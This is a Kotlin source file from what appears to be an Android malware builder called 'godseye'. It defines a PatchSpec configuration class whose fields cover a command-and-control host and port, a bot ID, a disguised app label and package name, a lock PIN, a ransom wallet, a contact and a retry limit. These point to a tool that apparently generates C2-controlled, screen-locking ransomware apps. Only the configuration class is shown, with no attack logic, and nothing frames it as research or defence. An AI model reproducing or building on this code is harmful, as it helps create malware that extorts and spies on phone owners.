// language: Kotlin, file: PatchSpec.kt, target: Android (generator)
package com.godseye.generator

data class PatchSpec(
    val c2Host: String,
    val c2Port: Int,
    val botId: String,
    val genId: String,
    val tokenHash: String,
    val appLabel: String,
    val pkgName: String,
    val scheme: String = "ws",
    val iconSet: Map<String, ByteArray> = emptyMap(),
    val versionName: String = "1.0",
    val lockPin: String = "",
    val wallet: String = "",
    val contact: String = "",
    val maxTries: Int = 5
)